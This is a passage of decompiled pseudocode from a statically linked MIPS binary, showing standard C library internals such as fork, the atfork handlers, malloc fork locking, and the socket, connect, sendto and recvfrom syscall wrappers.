  undefined4 in_HW_ULR;
  
  getHWRegister(in_HW_ULR);
  ____strtol_l_internal();
  return;
}

// ---- __isoc23_strtol_l @ 0040a264 ----

void __isoc23_strtol_l(void)

{
  ____strtol_l_internal();
  return;
}

// ---- __malloc_fork_lock_parent @ 0040fba8 ----

void __malloc_fork_lock_parent(void)

{
  int *piVar1;
  int *piVar2;
  
  if (PTR_004a4c14[-0x7fa0] != '\0') {
    if (*(int *)(PTR_004a4c14 + -0x7f9c) == 0) {
      *(undefined4 *)(PTR_004a4c14 + -0x7f9c) = 1;
      SYNC(0);
    }
    else {
      __lll_lock_wait_private(PTR_004a4c14 + -0x7f9c);
    }
    piVar2 = (int *)(PTR_004a4cac + 0x3d30);
    piVar1 = piVar2;
    do {
      if (*piVar1 == 0) {
        *piVar1 = 1;
        SYNC(0);
      }
      else {
        __lll_lock_wait_private(piVar1);
      }
      piVar1 = (int *)piVar1[0x111];
    } while (piVar1 != piVar2);
  }
  return;
}

// ---- __malloc_fork_unlock_parent @ 0040fc78 ----

void __malloc_fork_unlock_parent(void)

{
  undefined *puVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  if (PTR_004a4c14[-0x7fa0] != '\0') {
    piVar4 = (int *)(PTR_004a4cac + 0x3d30);
    piVar3 = piVar4;
    do {
      SYNC(0);
      iVar2 = *piVar3;
      *piVar3 = 0;
      if (1 < iVar2) {
        __lll_lock_wake_private(piVar3);
      }
      puVar1 = PTR_004a4c14;
      piVar3 = (int *)piVar3[0x111];
    } while (piVar3 != piVar4);
    SYNC(0);
    iVar2 = *(int *)(PTR_004a4c14 + -0x7f9c);
    *(undefined4 *)(PTR_004a4c14 + -0x7f9c) = 0;
    if (1 < iVar2) {
      __lll_lock_wake_private(puVar1 + -0x7f9c);
      return;
    }
  }
  return;
}

// ---- __malloc_fork_unlock_child @ 0040fd40 ----

void __malloc_fork_unlock_child(void)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 in_HW_ULR;
  
  if (PTR_004a4c14[-0x7fa0] != '\0') {
    iVar3 = getHWRegister(in_HW_ULR);
    puVar6 = *(undefined4 **)(PTR_004a5894 + iVar3);
    *(undefined4 *)(PTR_004a4c14 + -0x7f94) = 0;
    if (puVar6 != (undefined4 *)0x0) {
      puVar6[0x113] = 1;
    }
    puVar1 = PTR_004a4c14;
    puVar4 = (undefined4 *)(PTR_004a4cac + 0x3d30);
    *(undefined4 *)(PTR_004a4c14 + -0x7f98) = 0;
    puVar2 = puVar4;
    do {
      *puVar2 = 0;
      if (puVar6 != puVar2) {
        uVar5 = *(undefined4 *)(puVar1 + -0x7f98);
        puVar2[0x113] = 0;
        *(undefined4 **)(puVar1 + -0x7f98) = puVar2;
        puVar2[0x112] = uVar5;
      }
      puVar2 = (undefined4 *)puVar2[0x111];
    } while (puVar2 != puVar4);
    *(undefined4 *)(PTR_004a4c14 + -0x7f9c) = 0;
  }
  return;
}

// ---- fork @ 004149a0 ----
__pid_t fork(void)

{
  char cVar1;
  bool bVar2;
  undefined *puVar3;
  undefined *puVar4;
  undefined *puVar5;
  int iVar6;
  undefined4 uVar7;
  uint uVar8;
  uint *puVar9;
  int iVar10;
  int iVar11;
  int *piVar12;
  int *piVar13;
  undefined4 *puVar14;
  undefined *puVar15;
  undefined4 uVar16;
  undefined4 *puVar17;
  undefined4 in_HW_ULR;
  undefined8 uVar18;
  
  puVar3 = PTR___stack_chk_guard_004a4c10;
  iVar6 = *(int *)PTR___stack_chk_guard_004a4c10;
  iVar10 = getHWRegister(in_HW_ULR);
  iVar10 = *(int *)(iVar10 + -0x74e0);
  bVar2 = iVar10 != 0;
  uVar18 = __run_prefork_handlers(bVar2);
  uVar7 = (undefined4)((ulonglong)uVar18 >> 0x20);
  if (iVar10 == 0) {
    iVar10 = _Fork();
    if (iVar10 != 0) {
      iVar11 = getHWRegister(in_HW_ULR);
      uVar16 = *(undefined4 *)(PTR_004a58b8 + iVar11);
      puVar15 = PTR_004a58b8;
LAB_00414cc4:
      __run_postfork_handlers(2,bVar2,uVar7,(int)uVar18);
      if (iVar10 < 0) {
        iVar11 = getHWRegister(in_HW_ULR);
        *(undefined4 *)(puVar15 + iVar11) = uVar16;
      }
      goto LAB_00414cf0;
    }
    *(int *)PTR___fork_generation_004a4ff8 = *(int *)PTR___fork_generation_004a4ff8 + 4;
  }
  else {
    _IO_list_lock();
    if (PTR___malloc_fork_lock_parent_004a5020 != (undefined *)0x0) {
      __malloc_fork_lock_parent();
    }
    iVar10 = _Fork();
    puVar15 = PTR_004a58b8;
    if (iVar10 != 0) {
      iVar11 = getHWRegister(in_HW_ULR);
      uVar16 = *(undefined4 *)(PTR_004a58b8 + iVar11);
      if (PTR___malloc_fork_unlock_parent_004a5040 != (undefined *)0x0) {
        __malloc_fork_unlock_parent();
      }
      _IO_list_unlock();
      goto LAB_00414cc4;
    }
    *(int *)PTR___fork_generation_004a4ff8 = *(int *)PTR___fork_generation_004a4ff8 + 4;
    *(undefined4 *)PTR___nptl_nthreads_004a4e5c = 1;
    *(undefined4 *)PTR__dl_stack_cache_lock_004a5024 = 0;
    *(undefined4 *)PTR___default_pthread_attr_lock_004a5028 = 0;
    if (PTR___malloc_fork_unlock_child_004a502c != (undefined *)0x0) {
      __malloc_fork_unlock_child();
    }
    for (iVar10 = _IO_iter_begin(); iVar11 = _IO_iter_end(), iVar10 != iVar11;
        iVar10 = _IO_iter_next(iVar10)) {
      puVar9 = (uint *)_IO_iter_file(iVar10);
      if ((*puVar9 & 0x8000) == 0) {
        iVar11 = _IO_iter_file(iVar10);
        puVar17 = *(undefined4 **)(iVar11 + 0x48);
        *puVar17 = 0;
        puVar17[1] = 0;
        puVar17[2] = 0;
      }
    }
    _IO_list_resetlock();
  }
  puVar4 = PTR__dl_load_tls_lock_004a5000;
  puVar15 = PTR__dl_load_lock_004a4ffc;
  *(undefined4 *)PTR__dl_load_lock_004a4ffc = 0;
  *(undefined4 *)(puVar15 + 4) = 0;
  *(undefined4 *)(puVar15 + 8) = 0;
  *(undefined4 *)(puVar15 + 0xc) = 1;
  *(undefined4 *)(puVar15 + 0x10) = 0;
  *(undefined4 *)(puVar15 + 0x14) = 0;
  *(undefined4 *)puVar4 = 0;
  *(undefined4 *)(puVar4 + 4) = 0;
  *(undefined4 *)(puVar4 + 8) = 0;
  *(undefined4 *)(puVar4 + 0xc) = 1;
  *(undefined4 *)(puVar4 + 0x10) = 0;
  *(undefined4 *)(puVar4 + 0x14) = 0;
  puVar4 = PTR__dl_stack_used_004a5008;
  puVar15 = PTR__dl_in_flight_stack_004a5004;
  iVar10 = getHWRegister(in_HW_ULR);
  uVar8 = *(uint *)PTR__dl_in_flight_stack_004a5004;
  if (uVar8 == 0) {
    puVar17 = *(undefined4 **)PTR__dl_stack_used_004a5008;
  }
  else {
    piVar12 = (int *)(uVar8 & 0xfffffffe);
    if ((uVar8 & 1) == 0) {
      iVar11 = *piVar12;
      piVar12 = (int *)piVar12[1];
      *(int **)(iVar11 + 4) = piVar12;
      *piVar12 = iVar11;
      *(undefined4 *)puVar15 = 0;
      puVar17 = *(undefined4 **)puVar4;
    }
    else {
      puVar17 = *(undefined4 **)PTR__dl_stack_used_004a5008;
      piVar13 = (int *)puVar17[1];
      puVar9 = (uint *)PTR__dl_stack_used_004a5008;
      puVar14 = puVar17;
      if (piVar13 == (int *)PTR__dl_stack_used_004a5008) {
        puVar14 = *(undefined4 **)PTR__dl_stack_cache_004a5010;
        piVar13 = (int *)puVar14[1];
        puVar9 = (uint *)PTR__dl_stack_cache_004a5010;
        if (piVar13 != (int *)PTR__dl_stack_cache_004a5010) goto LAB_00414de8;
      }
      else {
LAB_00414de8:
        if (piVar12 != piVar13) {
          __libc_assert_fail(PTR_LAB_004a4c50 + 0x6430,PTR_LAB_004a4c50 + 0x6418,0x53,
                             PTR_LAB_004a4c50 + 0x6448);
        }
        *piVar12 = (int)puVar14;
        piVar12[1] = (int)puVar9;
        *puVar9 = (uint)piVar12;
        puVar17 = *(undefined4 **)puVar4;
      }
      *(undefined4 *)puVar15 = 0;
    }
  }
  puVar15 = PTR__dl_stack_cache_actsize_004a500c;
  if (puVar17 != (undefined4 *)puVar4) {
    do {
      if ((undefined4 *)(iVar10 + -0x74e0) == puVar17 + -0x18) {
LAB_00414ac8:
        puVar17 = (undefined4 *)*puVar17;
      }
      else {
        iVar11 = *(int *)puVar15;
        cVar1 = *(char *)(puVar17 + 0x6a);
        puVar17[2] = 0;
        *(int *)puVar15 = puVar17[0x81] + iVar11;
        if (cVar1 == '\0') goto LAB_00414ac8;
        puVar14 = puVar17 + 0x4b;
        memset(puVar17 + 10,0,0x100);
        *(undefined1 *)(puVar17 + 0x6a) = 0;
        do {
          if ((void *)*puVar14 != (void *)0x0) {
            memset((void *)*puVar14,0,0x100);
            *(undefined1 *)(puVar17 + 0x6a) = 1;
          }
          puVar14 = puVar14 + 1;
        } while (puVar14 != puVar17 + 0x6a);
        puVar17 = (undefined4 *)*puVar17;
      }
      puVar5 = PTR__dl_stack_cache_004a5010;
    } while (puVar17 != (undefined4 *)puVar4);
    if (*(undefined **)puVar4 != puVar4) {
      *(undefined **)(*(undefined **)puVar4 + 4) = PTR__dl_stack_cache_004a5010;
      piVar12 = *(int **)(puVar4 + 4);
      iVar11 = *(int *)puVar5;
      *piVar12 = iVar11;
      *(int **)(iVar11 + 4) = piVar12;
      *(undefined4 *)puVar5 = *(undefined4 *)puVar4;
    }
  }
  puVar15 = PTR__dl_stack_user_004a5014;
  iVar11 = *(int *)(iVar10 + -0x7480);
  piVar12 = *(int **)(iVar10 + -0x747c);
  cVar1 = *(char *)(iVar10 + -0x72d6);
  *(int **)(iVar11 + 4) = piVar12;
  *piVar12 = iVar11;
  *(undefined **)(puVar4 + 4) = puVar4;
  *(undefined **)puVar4 = puVar4;
  *(undefined **)(puVar15 + 4) = puVar15;
  *(undefined **)puVar15 = puVar15;
  if (cVar1 == '\0') {
    *(undefined **)(iVar10 + -0x7480) = puVar4;
    *(undefined **)(iVar10 + -0x747c) = puVar4;
    *(int *)(puVar4 + 4) = iVar10 + -0x7480;
    SYNC(0);
    *(int *)puVar4 = iVar10 + -0x7480;
  }
  else {
    *(undefined **)(iVar10 + -0x7480) = puVar15;
    *(undefined **)(iVar10 + -0x747c) = puVar15;
    *(int *)(puVar15 + 4) = iVar10 + -0x7480;
    SYNC(0);
    *(int *)puVar15 = iVar10 + -0x7480;
  }
  iVar10 = 0;
  __run_postfork_handlers(1,bVar2,uVar7,(int)uVar18);
LAB_00414cf0:
  if (iVar6 == *(int *)puVar3) {
    return iVar10;
  }
  __stack_chk_fail();
}

// ---- __register_atfork @ 00414ee0 ----

undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined4 *puVar3;
  int iVar4;
  uint uVar5;
  undefined *__ptr;
  int iVar6;
  uint uVar7;
  
  puVar1 = PTR_004a4c14;
  if (*(int *)(PTR_004a4c14 + -0x7f80) == 0) {
    *(undefined4 *)(PTR_004a4c14 + -0x7f80) = 1;
    SYNC(0);
  }
  else {
    __lll_lock_wait_private(PTR_004a4c14 + -0x7f80);
  }
  puVar2 = PTR_004a4c14;
  if (*(int *)(PTR_004a4c14 + -0x7f78) == 0 && *(int *)(PTR_004a4c14 + -0x7f74) == 0) {
    iVar6 = 0;
    *(undefined4 *)(PTR_004a4c14 + -0x7f6c) = 0x30;
    *(undefined **)(puVar2 + -0x7f68) = PTR_004a4c14 + -0x7f60;
    iVar4 = 0;
LAB_00414f88:
    puVar3 = (undefined4 *)(*(int *)(puVar2 + -0x7f68) + (iVar4 + iVar6) * 8);
  }
  else {
    if (*(int *)(PTR_004a4c14 + -0x7f6c) == -1) goto LAB_004150c4;
    iVar6 = *(int *)(PTR_004a4c14 + -0x7f70);
    iVar4 = iVar6 << 1;
    if (iVar6 != *(int *)(PTR_004a4c14 + -0x7f6c)) goto LAB_00414f88;
    iVar4 = __libc_dynarray_emplace_enlarge(PTR_004a4c14 + -0x7f70,PTR_004a4c14 + -0x7f60,0x18);
    __ptr = *(undefined **)(puVar2 + -0x7f68);
    if (iVar4 == 0) {
      if (__ptr != puVar2 + -0x7f60) {
        free(__ptr);
      }
      *(undefined **)(puVar2 + -0x7f68) = puVar2 + -0x7f60;
      *(undefined4 *)(puVar2 + -0x7f70) = 0;
      *(undefined4 *)(puVar2 + -0x7f6c) = 0xffffffff;
      goto LAB_004150c4;
    }
    iVar6 = *(int *)(puVar2 + -0x7f70);
    puVar3 = (undefined4 *)(__ptr + iVar6 * 0x18);
  }
  *(int *)(puVar2 + -0x7f70) = iVar6 + 1;
  if (puVar3 != (undefined4 *)0x0) {
    uVar5 = *(uint *)(puVar2 + -0x7f74);
    iVar4 = *(int *)(puVar2 + -0x7f78);
    *puVar3 = param_1;
    uVar7 = uVar5 + 1;
    puVar3[1] = param_2;
    puVar3[2] = param_3;
    iVar4 = (uint)(uVar7 < uVar5) + iVar4;
    puVar3[3] = param_4;
    if (iVar4 == 0 && uVar7 == 0) {
      __libc_fatal(PTR_LAB_004a4c50 + 0x6458);
    }
    *(int *)(puVar2 + -0x7f78) = iVar4;
    *(uint *)(puVar2 + -0x7f74) = uVar7;
    puVar3[4] = iVar4;
    puVar3[5] = uVar7;
    SYNC(0);
    iVar4 = *(int *)(puVar1 + -0x7f80);
    *(undefined4 *)(puVar1 + -0x7f80) = 0;
    if (1 < iVar4) {
      __lll_lock_wake_private(puVar1 + -0x7f80);
    }
    return 0;
  }
LAB_004150c4:
  SYNC(0);
  iVar4 = *(int *)(puVar1 + -0x7f80);
  *(undefined4 *)(puVar1 + -0x7f80) = 0;
  if (1 < iVar4) {
    __lll_lock_wake_private(puVar1 + -0x7f80);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 00415160 ----

void __unregister_atfork(int param_1)

{
  int *piVar1;
  bool bVar2;
  undefined4 *puVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  uint uVar10;
  int iVar11;
  undefined4 *puVar12;
  int iVar13;
  undefined4 *puVar14;
  undefined4 *puVar15;
  undefined4 uVar16;
  undefined4 uVar17;
  undefined4 uVar18;
  
  puVar4 = PTR_004a4c14;
  if (*(int *)(PTR_004a4c14 + -0x7f80) == 0) {
    *(undefined4 *)(PTR_004a4c14 + -0x7f80) = 1;
    SYNC(0);
  }
  else {
    __lll_lock_wait_private(PTR_004a4c14 + -0x7f80);
  }
  puVar5 = PTR_004a4c14;
  iVar13 = *(int *)(PTR_004a4c14 + -0x7f70);
  if (iVar13 != 0) {
    iVar11 = 0;
    puVar7 = *(undefined4 **)(PTR_004a4c14 + -0x7f68);
    do {
      iVar11 = iVar11 + 1;
      if (param_1 == puVar7[3]) {
        puVar14 = *(undefined4 **)(PTR_004a4c14 + -0x7f68) + iVar13 * 6;
        puVar3 = puVar7;
        while (puVar9 = puVar3 + 6, puVar9 != puVar14) {
          piVar1 = puVar3 + 9;
          puVar15 = puVar3 + 10;
          puVar6 = puVar7;
          puVar3 = puVar9;
          if (*piVar1 != param_1) {
            do {
              puVar12 = puVar6;
              puVar8 = puVar9;
              puVar9 = puVar8 + 4;
              uVar18 = puVar8[1];
              uVar17 = puVar8[2];
              uVar16 = puVar8[3];
              *puVar12 = *puVar8;
              puVar12[1] = uVar18;
              puVar12[2] = uVar17;
              puVar12[3] = uVar16;
              puVar6 = puVar12 + 4;
            } while (puVar9 != puVar15);
            puVar7 = puVar7 + 6;
            uVar16 = puVar8[5];
            puVar12[4] = *puVar9;
            puVar12[5] = uVar16;
          }
        }
        if (puVar14 != puVar7) {
          bVar2 = false;
          uVar10 = 0;
          do {
            uVar10 = uVar10 + 1;
            if (iVar13 != 0) {
              iVar13 = iVar13 + -1;
              bVar2 = true;
            }
          } while (uVar10 < (uint)(((int)puVar14 - (int)puVar7 >> 3) * -0x55555555));
          if (bVar2) {
            *(int *)(puVar5 + -0x7f70) = iVar13;
          }
        }
        break;
      }
      puVar7 = puVar7 + 6;
    } while (iVar13 != iVar11);
  }
  SYNC(0);
  iVar13 = *(int *)(puVar4 + -0x7f80);
  *(undefined4 *)(puVar4 + -0x7f80) = 0;
  if (iVar13 < 2) {
    return;
  }
  __lll_lock_wake_private(puVar4 + -0x7f80);
  return;
}

// ---- __run_prefork_handlers @ 00415308 ----

undefined8 __run_prefork_handlers(int param_1)

{
  uint *puVar1;
  undefined8 uVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  undefined4 *unaff_s1;
  uint uVar9;
  undefined *unaff_s3;
  uint unaff_s4;
  uint unaff_s5;
  
  if (param_1 != 0) {
    if (*(int *)(PTR_004a4c14 + -0x7f80) == 0) {
      *(undefined4 *)(PTR_004a4c14 + -0x7f80) = 1;
      SYNC(0);
    }
    else {
      __lll_lock_wait_private(PTR_004a4c14 + -0x7f80);
    }
  }
  puVar3 = PTR_004a4c14;
  uVar6 = *(uint *)(PTR_004a4c14 + -0x7f70);
  uVar2 = *(undefined8 *)(PTR_004a4c14 + -0x7f78);
  if (uVar6 == 0) {
    return uVar2;
  }
  uVar7 = uVar6 - 1;
  uVar8 = uVar6;
  if (uVar6 <= uVar7) goto LAB_00415498;
  unaff_s1 = (undefined4 *)(uVar7 * 2);
  uVar9 = uVar6;
LAB_004153b0:
  puVar4 = PTR_004a4c14;
  iVar5 = *(int *)(puVar3 + -0x7f68);
  unaff_s1 = (undefined4 *)(iVar5 + ((int)unaff_s1 + uVar7) * 8);
  unaff_s5 = unaff_s1[4];
  unaff_s4 = unaff_s1[5];
  uVar8 = uVar7;
  if ((code *)*unaff_s1 != (code *)0x0) {
    unaff_s3 = PTR_004a4c14;
    if (param_1 != 0) goto LAB_004154a4;
    (*(code *)*unaff_s1)();
    uVar6 = *(uint *)(puVar3 + -0x7f70);
    iVar5 = *(int *)(puVar3 + -0x7f68);
    unaff_s3 = puVar4;
  }
LAB_004153ec:
  iVar5 = iVar5 + uVar9 * 0x18;
  if (uVar8 == 0) {
    return uVar2;
  }
  do {
    uVar7 = uVar8 - 1;
    if (uVar7 < uVar6) {
      puVar1 = (uint *)(iVar5 + -0x20);
      iVar5 = iVar5 + -0x18;
      if (*puVar1 < unaff_s5) break;
      if (*puVar1 == unaff_s5) goto LAB_00415474;
    }
    else {
      iVar5 = __libc_dynarray_at_failure();
LAB_00415474:
      if (*(uint *)(iVar5 + -4) < unaff_s4) break;
    }
    uVar8 = uVar7;
    if (uVar7 == 0) {
      return uVar2;
    }
  } while( true );
  uVar7 = uVar8 - 1;
  unaff_s1 = (undefined4 *)(uVar7 * 2);
  uVar9 = uVar8;
  if (uVar6 <= uVar7) {
LAB_00415498:
    __libc_dynarray_at_failure();
    uVar9 = uVar8;
LAB_004154a4:
    SYNC(0);
    iVar5 = *(int *)(unaff_s3 + -0x7f80);
    *(undefined4 *)(unaff_s3 + -0x7f80) = 0;
    if (iVar5 < 2) {
      (*(code *)*unaff_s1)();
    }
    else {
      __lll_lock_wake_private(unaff_s3 + -0x7f80);
      (*(code *)*unaff_s1)();
    }
    uVar8 = uVar7;
    if (*(int *)(unaff_s3 + -0x7f80) == 0) {
      *(undefined4 *)(unaff_s3 + -0x7f80) = 1;
      SYNC(0);
      uVar6 = *(uint *)(puVar3 + -0x7f70);
      iVar5 = *(int *)(puVar3 + -0x7f68);
    }
    else {
      __lll_lock_wait_private(unaff_s3 + -0x7f80);
      uVar6 = *(uint *)(puVar3 + -0x7f70);
      iVar5 = *(int *)(puVar3 + -0x7f68);
    }
    goto LAB_004153ec;
  }
  goto LAB_004153b0;
}

// ---- __run_postfork_handlers @ 00415550 ----

void __run_postfork_handlers(int param_1,int param_2,uint param_3,uint param_4)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  uint *puVar4;
  int iVar5;
  undefined *puVar6;
  undefined *puVar7;
  uint uVar8;
  undefined *puVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  code *pcVar13;
  
  puVar2 = PTR_004a4c14;
  puVar7 = *(undefined **)(PTR_004a4c14 + -0x7f70);
  if (puVar7 != (undefined *)0x0) {
    puVar9 = (undefined *)0x0;
    puVar6 = PTR_004a4c14 + -0x7f70;
LAB_004155b4:
    iVar10 = (int)puVar9 * 0x18;
    iVar11 = *(int *)(puVar6 + 8) + iVar10;
    uVar12 = *(uint *)(iVar11 + 0x10);
    uVar8 = *(uint *)(iVar11 + 0x14);
    if ((uVar12 <= param_3) && ((uVar12 != param_3 || (uVar8 <= param_4)))) {
      puVar3 = PTR_004a4c14;
      if (param_2 != 0) goto LAB_00415624;
      if (param_1 == 1) {
        if (*(code **)(iVar11 + 8) != (code *)0x0) {
          (**(code **)(iVar11 + 8))();
          goto LAB_00415700;
        }
      }
      else if ((param_1 == 2) && (*(code **)(iVar11 + 4) != (code *)0x0)) {
        (**(code **)(iVar11 + 4))();
LAB_00415700:
        puVar7 = *(undefined **)(puVar2 + -0x7f70);
        if (puVar7 <= puVar9) goto LAB_00415694;
        goto LAB_00415710;
      }
LAB_004155fc:
      puVar9 = puVar9 + 1;
      bVar1 = puVar9 < puVar7;
LAB_00415600:
      if (!bVar1) goto LAB_00415744;
      puVar7 = *(undefined **)(puVar2 + -0x7f70);
      if (puVar9 < puVar7) goto LAB_004155b4;
      puVar6 = puVar9;
      puVar3 = (undefined *)__libc_dynarray_at_failure(puVar7);
LAB_00415624:
      SYNC(0);
      iVar5 = *(int *)(puVar3 + -0x7f80);
      *(undefined4 *)(puVar3 + -0x7f80) = 0;
      if (iVar5 < 2) {
        if (param_1 != 1) goto LAB_00415650;
LAB_004157f0:
        pcVar13 = *(code **)(iVar11 + 8);
joined_r0x00415824:
        if (pcVar13 != (code *)0x0) {
          (*pcVar13)();
        }
      }
      else {
        __lll_lock_wake_private(puVar3 + -0x7f80);
        if (param_1 == 1) goto LAB_004157f0;
LAB_00415650:
        if (param_1 == 2) {
          pcVar13 = *(code **)(iVar11 + 4);
          goto joined_r0x00415824;
        }
      }
      if (*(int *)(puVar3 + -0x7f80) == 0) {
        *(undefined4 *)(puVar3 + -0x7f80) = 1;
        SYNC(0);
      }
      else {
        __lll_lock_wait_private(puVar3 + -0x7f80);
      }
      puVar7 = *(undefined **)(puVar2 + -0x7f70);
      if (puVar9 < puVar7) {
LAB_00415710:
        iVar5 = *(int *)(puVar6 + 8);
        iVar10 = iVar5 + iVar10;
        if ((*(uint *)(iVar10 + 0x10) == uVar12) && (*(uint *)(iVar10 + 0x14) == uVar8))
        goto LAB_004155fc;
      }
      else {
LAB_00415694:
        if (puVar7 == (undefined *)0x0) goto LAB_00415744;
        iVar5 = *(int *)(puVar6 + 8);
      }
      puVar4 = (uint *)(iVar5 + 0x10);
      puVar9 = (undefined *)0x0;
      while (*puVar4 <= uVar12) {
        if ((*puVar4 == uVar12) && (uVar8 < puVar4[1])) {
          bVar1 = puVar9 < puVar7;
          goto LAB_00415600;
        }
        puVar9 = puVar9 + 1;
        puVar4 = puVar4 + 6;
        if (puVar7 <= puVar9) goto LAB_00415744;
      }
      bVar1 = puVar9 < puVar7;
      goto LAB_00415600;
    }
  }
LAB_00415744:
  puVar2 = PTR_004a4c14;
  if (param_2 != 0) {
    SYNC(0);
    iVar10 = *(int *)(PTR_004a4c14 + -0x7f80);
    *(undefined4 *)(PTR_004a4c14 + -0x7f80) = 0;
    if (1 < iVar10) {
      __lll_lock_wake_private(puVar2 + -0x7f80);
      return;
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 004158ac ----

void __libc_atfork_freemem(void)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  undefined *puVar4;
  
  puVar1 = PTR_004a4c14;
  if (*(int *)(PTR_004a4c14 + -0x7f80) == 0) {
    *(undefined4 *)(PTR_004a4c14 + -0x7f80) = 1;
    SYNC(0);
  }
  else {
    __lll_lock_wait_private(PTR_004a4c14 + -0x7f80);
  }
  puVar2 = PTR_004a4c14;
  puVar4 = PTR_004a4c14 + -0x7f60;
  if (*(undefined **)(PTR_004a4c14 + -0x7f68) != puVar4) {
    free(*(undefined **)(PTR_004a4c14 + -0x7f68));
  }
  *(undefined4 *)(puVar2 + -0x7f70) = 0;
  *(undefined **)(puVar2 + -0x7f68) = puVar4;
  *(undefined4 *)(puVar2 + -0x7f6c) = 0x30;
  SYNC(0);
  iVar3 = *(int *)(puVar1 + -0x7f80);
  *(undefined4 *)(puVar1 + -0x7f80) = 0;
  if (iVar3 < 2) {
    return;
  }
  __lll_lock_wake_private(puVar1 + -0x7f80);
  return;
}

// ---- connect @ 00418ff0 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int in_a3;
  undefined4 in_HW_ULR;
  
  iVar3 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar3 + -0x74e0) == 0) {
    uVar1 = 0x104a;
    syscall(0);
    if (in_a3 != 0) {
      uVar1 = 0xffffefb6;
    }
    iVar3 = -uVar1;
    if (0xfffff000 < uVar1) {
      iVar4 = getHWRegister(in_HW_ULR);
      uVar1 = 0xffffffff;
      *(int *)(PTR_004a58b8 + iVar4) = iVar3;
    }
    return uVar1;
  }
  uVar2 = __pthread_enable_asynccancel();
  uVar1 = 0x104a;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffefb6;
  }
  iVar3 = -uVar1;
  if (0xfffff000 < uVar1) {
    __addr = (sockaddr *)getHWRegister(in_HW_ULR);
    uVar1 = 0xffffffff;
    *(int *)(PTR_004a58b8 + (int)__addr) = iVar3;
  }
  __pthread_disable_asynccancel(uVar2,__addr,__len);
  return uVar1;
}

// ---- recvfrom @ 00419510 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 in_HW_ULR;
  undefined8 uVar5;
  
  iVar3 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar3 + -0x74e0) == 0) {
    uVar5 = __mips_syscall6();
    uVar2 = (uint)((ulonglong)uVar5 >> 0x20);
    if ((int)uVar5 != 0) {
      uVar2 = -uVar2;
    }
    iVar3 = -uVar2;
    if (0xfffff000 < uVar2) {
      iVar4 = getHWRegister(in_HW_ULR);
      uVar2 = 0xffffffff;
      *(int *)(PTR_004a58b8 + iVar4) = iVar3;
    }
    return uVar2;
  }
  uVar1 = __pthread_enable_asynccancel();
  uVar5 = __mips_syscall6(__fd,__buf,__n,__flags,__addr,__addr_len,0x1050);
  uVar2 = (uint)((ulonglong)uVar5 >> 0x20);
  if ((int)uVar5 != 0) {
    uVar2 = -uVar2;
  }
  iVar3 = -uVar2;
  if (0xfffff000 < uVar2) {
    iVar4 = getHWRegister(in_HW_ULR);
    uVar2 = 0xffffffff;
    *(int *)(PTR_004a58b8 + iVar4) = iVar3;
  }
  __pthread_disable_asynccancel(uVar1);
  return uVar2;
}

// ---- sendto @ 004197a0 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 in_HW_ULR;
  undefined8 uVar5;
  
  iVar3 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar3 + -0x74e0) == 0) {
    uVar5 = __mips_syscall6();
    uVar2 = (uint)((ulonglong)uVar5 >> 0x20);
    if ((int)uVar5 != 0) {
      uVar2 = -uVar2;
    }
    iVar3 = -uVar2;
    if (0xfffff000 < uVar2) {
      iVar4 = getHWRegister(in_HW_ULR);
      uVar2 = 0xffffffff;
      *(int *)(PTR_004a58b8 + iVar4) = iVar3;
    }
    return uVar2;
  }
  uVar1 = __pthread_enable_asynccancel();
  uVar5 = __mips_syscall6(__fd,__buf,__n,__flags,__addr,__addr_len,0x1054);
  uVar2 = (uint)((ulonglong)uVar5 >> 0x20);
  if ((int)uVar5 != 0) {
    uVar2 = -uVar2;
  }
  iVar3 = -uVar2;
  if (0xfffff000 < uVar2) {
    iVar4 = getHWRegister(in_HW_ULR);
    uVar2 = 0xffffffff;
    *(int *)(PTR_004a58b8 + iVar4) = iVar3;
  }
  __pthread_disable_asynccancel(uVar1);
  return uVar2;
}

// ---- socket @ 00419b2c ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    return 0x1057;
  }
  iVar1 = (*(code *)PTR___syscall_error_004a4ee8)();
  return iVar1;
}

// ---- __isoc23_strtoul @ 0041d70c ----

void __isoc23_strtoul(void)

{
  undefined4 in_HW_ULR;
  
  getHWRegister(in_HW_ULR);
  ____strtoul_l_internal();
  return;
}

// ---- __isoc23_strtoul_l @ 0041ddac ----

void __isoc23_strtoul_l(void)

{
  ____strtoul_l_internal();
  return;
}

// ---- _Fork @ 0042f540 ----

uint _Fork(void)

{
  int iVar1;
  uint uVar2;
  undefined4 in_HW_ULR;
  undefined8 uVar3;
  
  iVar1 = getHWRegister(in_HW_ULR);
  uVar3 = __mips_syscall5(0x1200012,0,0,0,iVar1 + -0x7478,0x1018);
  uVar2 = (uint)((ulonglong)uVar3 >> 0x20);
  if ((int)uVar3 != 0) {
    uVar2 = -uVar2;
  }
  if (uVar2 < 0xfffff001) {
    if (uVar2 == 0) {
      iVar1 = getHWRegister(in_HW_ULR);
